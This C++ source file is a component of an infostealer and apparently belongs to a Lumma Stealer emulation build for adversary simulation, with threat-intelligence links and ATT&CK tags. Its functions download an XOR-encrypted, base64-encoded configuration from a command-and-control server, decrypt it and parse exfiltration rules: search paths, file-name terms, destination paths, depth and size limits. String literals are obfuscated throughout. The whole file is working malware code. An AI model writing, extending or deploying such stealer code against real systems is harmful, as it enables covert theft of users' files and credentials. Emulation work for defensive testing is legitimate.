/*
 * This file implements functionality for downloading and parsing the infostealer configuration
 */

#include "config.hpp"
#include "util.hpp"
#include "pi_base64.hpp"
#include "xor.hpp"

#define VERSION_KEY_STR "\"v\":"
#define EXFIL_KEY_STR "\"ex\":"
#define TYPE_KEY_STR "\"t\":"
#define SEARCH_PATH_KEY_STR "\"p\":"
#define SEARCH_TERMS_KEY_STR "\"m\":"
#define DEST_PATH_KEY_STR "\"z\":"
#define DEPTH_KEY_STR "\"d\":"
#define MAX_SIZE_KEY_STR "\"fs\":"

// Adds the specified search term to the specified exfil_config struct.
// Returns true on success, false otherwise.
bool AddSearchTerm(exfil_config* p_exfil_cfg, const wchar_t* term) {
    if (p_exfil_cfg->num_search_terms == MAX_SEARCH_TERMS) {
        return false;
    }
    p_exfil_cfg->search_terms[p_exfil_cfg->num_search_terms][0] = L'\0';
    ConcatWStrn(p_exfil_cfg->search_terms[p_exfil_cfg->num_search_terms], term, MAX_SEARCH_TERM_LEN + 1);
    p_exfil_cfg->num_search_terms = p_exfil_cfg->num_search_terms + 1;
    return true;
}

// Lazy JSON parsing helper function.
// Starting at start_index, returns the index of the first non-whitespace
// character encountered
int _advance_whitespace(const char* cfg_blob, int start_index) {
    int i = start_index;
    char curr;
    while (true) {
        curr = cfg_blob[i];
        if (!_is_whitespace(curr)) {
            return i;
        }
        i++;
    }
}

// Lazy JSON parsing helper function.
// Starting at start_index in cfg_blob, extracts the next string value
// and stores it in val_buf as a wide string.
// Assumes val_buf is already zeroed out.
// Returns the index after the string value's closing double quote.
int _processStrVal(const char* cfg_blob, int start_index, wchar_t* val_buf, size_t max_char) {
    char* dst_ptr = reinterpret_cast<char*>(val_buf);
    int i = _advance_whitespace(cfg_blob, start_index);
    char curr = cfg_blob[i];
    if (curr != '"') {
        // String values must start with a quote
        return -1;
    }

    int char_count = 0;
    i++;
    char next;
    while (true) {
        curr = cfg_blob[i];
        if (curr == '\0') {
            return -1;
        } else if (curr == '\\') {
            if (char_count == max_char) {
                return -1; // string passed limit
            }

            // Handle escape. Config string entries only allow escaped quotes and backslashes
            next = cfg_blob[++i];
            if (next == '"' || next == '\\') {
                // Lazy conversion to wide char
                dst_ptr[char_count*2] = next;
                dst_ptr[char_count*2 + 1] = 0;
                i++;
                char_count++;
            } else {
                return -1;
            }
        } else if (curr == '"') {
            // End of string
            i++;
            break;
        } else if (char_count == max_char) {
            return -1; // string passed limit
        } else {
            // Lazy conversion to wide char
            dst_ptr[char_count*2] = curr;
            dst_ptr[char_count*2 + 1] = 0;
            i++;
            char_count++;
        }
    }

    // val_buf is already zeroed out, so no need to add null terminator 
    return i;
}

// Lazy JSON parsing helper function.
// Starting at start_index in cfg_blob, extracts the next int value
// and stores it in val_buf as a DWORD.
// Returns the index after the value digits on success, otherwise -1.
int _processIntVal(const char* cfg_blob, int start_index, PDWORD val_buf) {
    int i = _advance_whitespace(cfg_blob, start_index);
    DWORD val = 0;
    int digit_count = 0;
    char curr;
    while (true) {
        curr = cfg_blob[i];
        if (curr == ',' || curr == '}' || _is_whitespace(curr)) {
            if (digit_count == 0) {
                // no digits provided
                return -1;
            }
            *val_buf = val;
            return i;
        }
        if (digit_count) {
            val *= 10;
        }
        switch (curr) {
            case '0':
                break;
            case '1':
                val += 1;
                break;
            case '2':
                val += 2;
                break;
            case '3':
                val += 3;
                break;
            case '4':
                val += 4;
                break;
            case '5':
                val += 5;
                break;
            case '6':
                val += 6;
                break;
            case '7':
                val += 7;
                break;
            case '8':
                val += 8;
                break;
            case '9':
                val += 9;
                break;
            default:
                // only digits or comma
                return -1;
        }
        digit_count++;
        i++;
    }
}

// Lazy JSON parsing helper function.
// Starting at start_index in cfg_blob, parses the list of string values
// and stores them in the exfil_config struct.
// Returns the index after the list closing bracket on success, otherwise -1.
int _processSearchTermsList(const char* cfg_blob, int start_index, exfil_config* cfg) {
    int index = _advance_whitespace(cfg_blob, start_index);
    cfg->num_search_terms = 0;

    // List must start with opening bracket
    char curr = cfg_blob[index];
    if (curr != '[') {
        return -1;
    }

    index = _advance_whitespace(cfg_blob, index+1);
    curr = cfg_blob[index];
    if (curr == ']') {
        // Empty list
        return index+1;
    }

    while (true) {
        index = _processStrVal(
            cfg_blob,
            index,
            cfg->search_terms[cfg->num_search_terms],
            MAX_SEARCH_TERM_LEN
        );
        if (index < 0) {
            return -1;
        }
        cfg->num_search_terms += 1;

        // If next non-whitespace char is a comma, we should expect search terms.
        // Otherwise, expect closing bracket
        index = _advance_whitespace(cfg_blob, index);
        curr = cfg_blob[index];
        if (curr == ',') {
            index++;
        } else if (curr == ']') {
            index++;
            break;
        } else {
            // Must be either bracket or comma
            return -1;
        }
    }
    return index;
}

// Lazy JSON parsing helper function.
// Starting at start_index in cfg_blob, parses the list of exfil config JSON dictionary entries
// and stores them in the stealer_config struct.
// Returns the index after the list closing brace on success, otherwise -1.
int _processExfilList(const char* cfg_blob, int start_index, stealer_config* cfg) {
    int index = _advance_whitespace(cfg_blob, start_index);
    
    // List must start with opening bracket
    char curr = cfg_blob[index];
    if (curr != '[') {
        return -1;
    }

    index = _advance_whitespace(cfg_blob, index+1);
    curr = cfg_blob[index];
    if (curr == ']') {
        // Empty list
        return index+1;
    }

    int exfil_entry_index = 0;
    while (true) {
        if (cfg->num_exfil_cfgs == MAX_EXFIL_CONFIGS) {
            // Too many exfil entries
            return -1;
        }

        // Next char must be opening brace
        index = _advance_whitespace(cfg_blob, index);
        curr = cfg_blob[index];
        if (curr != '{') {
            return -1;
        }

        // Iterate through key/value pairs for this dict entry
        while (true) {
            index = _advance_whitespace(cfg_blob, index+1);
            curr = cfg_blob[index];
            if (curr != '"') {
                // Expected key to start with double quote
                return -1;
            }

            // Process value according to key strings
            if (strneq(cfg_blob + index, TYPE_KEY_STR, strlen(TYPE_KEY_STR))) {
                // Process type
                index = _processIntVal(
                    cfg_blob,
                    index + strlen(TYPE_KEY_STR),
                    &(cfg->exfil_cfgs[exfil_entry_index].type)
                );
                if (index < 0) {
                    return -1;
                }
            } else if (strneq(cfg_blob + index, DEPTH_KEY_STR, strlen(DEPTH_KEY_STR))) {
                // Process recursion depth
                index = _processIntVal(
                    cfg_blob,
                    index + strlen(DEPTH_KEY_STR),
                    &(cfg->exfil_cfgs[exfil_entry_index].depth)
                );
                if (index < 0) {
                    return -1;
                }
            } else if (strneq(cfg_blob + index, MAX_SIZE_KEY_STR, strlen(MAX_SIZE_KEY_STR))) {
                // Process max file size to exfil
                index = _processIntVal(
                    cfg_blob,
                    index + strlen(MAX_SIZE_KEY_STR),
                    &(cfg->exfil_cfgs[exfil_entry_index].max_file_size)
                );
                if (index < 0) {
                    return -1;
                }
            } else if (strneq(cfg_blob + index, SEARCH_PATH_KEY_STR, strlen(SEARCH_PATH_KEY_STR))) {
                // Process search path string
                index = _processStrVal(
                    cfg_blob,
                    index + strlen(SEARCH_PATH_KEY_STR),
                    cfg->exfil_cfgs[exfil_entry_index].search_path,
                    MAX_PATH
                );
                if (index < 0) {
                    return -1;
                }
            } else if (strneq(cfg_blob + index, DEST_PATH_KEY_STR, strlen(DEST_PATH_KEY_STR))) {
                // Process dest path string
                index = _processStrVal(
                    cfg_blob,
                    index + strlen(DEST_PATH_KEY_STR),
                    cfg->exfil_cfgs[exfil_entry_index].dest_path,
                    MAX_PATH
                );
                if (index < 0) {
                    return -1;
                }
            } else if (strneq(cfg_blob + index, SEARCH_TERMS_KEY_STR, strlen(SEARCH_TERMS_KEY_STR))) {
                // Process search terms
                index = _processSearchTermsList(
                    cfg_blob,
                    index + strlen(SEARCH_TERMS_KEY_STR),
                    &(cfg->exfil_cfgs[exfil_entry_index])
                );
                if (index < 0) {
                    return -1;
                }
            } else {
                // unsupported key string
                return -1;
            }

            // If next non-whitespace char is a comma, we should expect more key/value pairs.
            // Otherwise, expect closing brace
            index = _advance_whitespace(cfg_blob, index);
            curr = cfg_blob[index];
            if (curr == ',') {
                index++;
            } else if (curr == '}') {
                index++;
                break;
            } else {
                // Must be either brace or comma
                return -1;
            }
        }

        exfil_entry_index++;
        cfg->num_exfil_cfgs += 1;

        // If next non-whitespace char is a comma, we should expect more key/value pairs.
        // Otherwise, expect closing bracket
        index = _advance_whitespace(cfg_blob, index);
        curr = cfg_blob[index];
        if (curr == ',') {
            index++;
        } else if (curr == ']') {
            index++;
            break;
        } else {
            // Must be either bracket or comma
            return -1;
        }
    }
    return index;
}

/*
 * ParseConfig:
 *      About:
 *          Performs lazy JSON parsing of cfg_blog string into stealer_config struct.
 *      Result:
 *          ERROR_SUCCESS on success, otherwise error code.
 *      CTI:
 *          https://www.microsoft.com/en-us/security/blog/2025/05/21/lumma-stealer-breaking-down-the-delivery-techniques-and-capabilities-of-a-prolific-infostealer/
 *          https://www.trellix.com/blogs/research/a-deep-dive-into-the-latest-version-of-lumma-infostealer/
 */
DWORD ParseConfig(const char* cfg_blob, stealer_config* cfg) {
    pi_memset(cfg, 0, sizeof(stealer_config));

    // Get start of JSON blob
    int i_open_brace = 0;
    char curr;
    for (int i = 0; ; i++) {
        curr = cfg_blob[i];
        if (curr == '\0') {
            // String ended - no opening brace
            return FAIL_MALFORMED_CONFIG;
        } else if (curr == '{') {
            i_open_brace = i;
            break;
        } else if (!_is_whitespace(curr)) {
            // JSON blob did not start with opening brace
            return FAIL_MALFORMED_CONFIG;
        }
    }

    char key_buf[MAX_JSON_KEY_LEN + 1];
    int index = i_open_brace + 1;
    while (true) {
        // not currently quoted, need to get key string
        index = _advance_whitespace(cfg_blob, index);
        curr = cfg_blob[index];
        if (curr == '\0') {
            // String ended before next key
            return FAIL_MALFORMED_CONFIG;
        } else if (curr == '}') {
            // JSON ended before next key
            return FAIL_MALFORMED_CONFIG;
        } else if (curr != '"') {
            // Expected key to start with double quote
            return FAIL_MALFORMED_CONFIG;
        }

        // Process value according to key strings
        if (strneq(cfg_blob + index, VERSION_KEY_STR, strlen(VERSION_KEY_STR))) {
            // Process version
            index = _processIntVal(cfg_blob, index + strlen(VERSION_KEY_STR), &(cfg->version));
            if (index < 0) {
                return FAIL_MALFORMED_CONFIG;
            }
        } else if (strneq(cfg_blob + index, EXFIL_KEY_STR, strlen(EXFIL_KEY_STR))) {
            // Process list of exfil config structs
            index = _processExfilList(cfg_blob, index + strlen(EXFIL_KEY_STR), cfg);
            if (index < 0) {
                return FAIL_MALFORMED_CONFIG;
            }
        } else {
            // unsupported key string
            return FAIL_MALFORMED_CONFIG;
        }

        // If next non-whitespace char is a comma, we should expect more key/value pairs.
        // Otherwise, expect closing brace
        index = _advance_whitespace(cfg_blob, index);
        curr = cfg_blob[index];
        if (curr == ',') {
            index++;
        } else if (curr == '\0') {
            // String ended - no closing brace
            return FAIL_MALFORMED_CONFIG;
        } else if (curr == '}') {
            // make sure the JSON string ends here
            index = _advance_whitespace(cfg_blob, index+1);
            curr = cfg_blob[index];
            if (curr == '\0') {
                // end of JSON string
                break;
            } else {
                // non-whitespace characters at end of JSON string
                return FAIL_MALFORMED_CONFIG;
            }
        } else {
            // Must be either brace or comma
            return FAIL_MALFORMED_CONFIG;
        }
    }

    // Check config for required fields
    if (cfg->version != 4) {
        return FAIL_WRONG_CONFIG_VER;
    }
    return ERROR_SUCCESS;
}

/*
 * FetchConfig:
 *      About:
 *          Downloads the stealer configuration from the C2 server, then decodes, decrypts, 
 *          and parses it.
 *          The configuration is XOR-encrypted and base64-encoded (the first
 *          4 bytes of the configuration are the XOR key)
 *      Result:
 *          ERROR_SUCCESS on success, otherwise error code.
 *      MITRE ATT&CK Techniques:
 *          T1027.013: Obfuscated Files or Information: Encrypted/Encoded File
 *          T1140: Deobfuscate/Decode Files or Information
 *          T1071.001: Application Layer Protocol: Web Protocols
 *      CTI:
 *          https://outpost24.com/blog/lummac2-anti-sandbox-technique-trigonometry-human-detection/
 *          https://www.fortinet.com/blog/threat-research/lumma-variant-on-youtube
 *          https://www.microsoft.com/en-us/security/blog/2025/05/21/lumma-stealer-breaking-down-the-delivery-techniques-and-capabilities-of-a-prolific-infostealer/
 *          https://securityscorecard.com/wp-content/uploads/2024/01/Whitepaper-Revisiting-Heavens-Gate-With-Lumma-Stealer.pdf
 *          https://www.trellix.com/blogs/research/a-deep-dive-into-the-latest-version-of-lumma-infostealer/
 */
DWORD FetchConfig(comms_context* ctx, stealer_config* cfg) {
    char config_request[64];
    pi_memset(config_request, 0, 64);
#ifdef COMPILE_FOR_PROTECTIONS
    pi_memcpy(config_request, XOR_LIT("uid=muldoonlives&cid=0"), strlen(XOR_LIT("uid=muldoonlives&cid=0")));
#else
    pi_memcpy(config_request, XOR_LIT("uid=dennisthemenace&cid=0"), strlen(XOR_LIT("uid=dennisthemenace&cid=0")));
#endif
    DWORD result = PerformHttpPost(
        ctx,
        XOR_WIDE_LIT(L"Content-Type: application/x-www-form-urlencoded"),
        config_request,
        strlen(config_request)
    );
    if (result != ERROR_SUCCESS) { 
        return result;
    }

    AesLogger::LogDebug(ctx->log_ctx, XOR_LIT("Decoding and decrypting config."));

    // Decode and decrypt config blob
    size_t decoded_len;
    if (!PI_Base64DecodeInPlace(
        reinterpret_cast<unsigned char*>(ctx->resp_buf),
        ctx->last_resp_len,
        &decoded_len
    )) {
        return FAIL_BASE64_DECODE_ERROR;
    }

    // XOR decrypt - first 4 bytes are key
    XorInPlace(
        reinterpret_cast<unsigned char*>(ctx->resp_buf) + CFG_XOR_KEY_LEN,
        decoded_len - CFG_XOR_KEY_LEN,
        reinterpret_cast<unsigned char*>(ctx->resp_buf),
        CFG_XOR_KEY_LEN
    );

    // Parse JSON blob into config
    char* cfg_buf = ctx->resp_buf + CFG_XOR_KEY_LEN;
    result = ParseConfig(cfg_buf, cfg);
    if (result != ERROR_SUCCESS) { 
        AesLogger::LogError(ctx->log_ctx, XOR_LIT("Failed to parse config data. Error code: %d"), result);
        return result;
    }

    return ERROR_SUCCESS;
}

// Logs the configuration information
void LogConfig(logger_ctx* log_ctx, stealer_config* cfg) {
    AesLogger::LogDebug(log_ctx, XOR_LIT("Configuration:"));
    AesLogger::LogDebug(log_ctx, XOR_LIT("\tVersion: %d"), cfg->version);
    char buf[MAX_PATH + 1];
    for (int i = 0; i < cfg->num_exfil_cfgs; i++) {
        AesLogger::LogDebug(log_ctx, XOR_LIT("\tExfil entry %d/%d:"), i+1, cfg->num_exfil_cfgs);
        AesLogger::LogDebug(log_ctx, XOR_LIT("\t\tType: %d"), cfg->exfil_cfgs[i].type);
        WideToNarrow(cfg->exfil_cfgs[i].search_path, buf, sizeof(buf));
        AesLogger::LogDebug(log_ctx, XOR_LIT("\t\tSearch path: %s"), buf);
        AesLogger::LogDebug(log_ctx, XOR_LIT("\t\tSearch terms (%d):"), cfg->exfil_cfgs[i].num_search_terms);
        for (int j = 0; j < cfg->exfil_cfgs[i].num_search_terms; j++) {
            WideToNarrow(cfg->exfil_cfgs[i].search_terms[j], buf, sizeof(buf));
            AesLogger::LogDebug(log_ctx, XOR_LIT("\t\t\t%s"), buf);
        }
        WideToNarrow(cfg->exfil_cfgs[i].dest_path, buf, sizeof(buf));
        AesLogger::LogDebug(log_ctx, XOR_LIT("\t\tDest path: %s"), buf);
        AesLogger::LogDebug(log_ctx, XOR_LIT("\t\tDepth: %d"), cfg->exfil_cfgs[i].depth);
        AesLogger::LogDebug(log_ctx, XOR_LIT("\t\tMax file size %d"), cfg->exfil_cfgs[i].max_file_size);
    }
}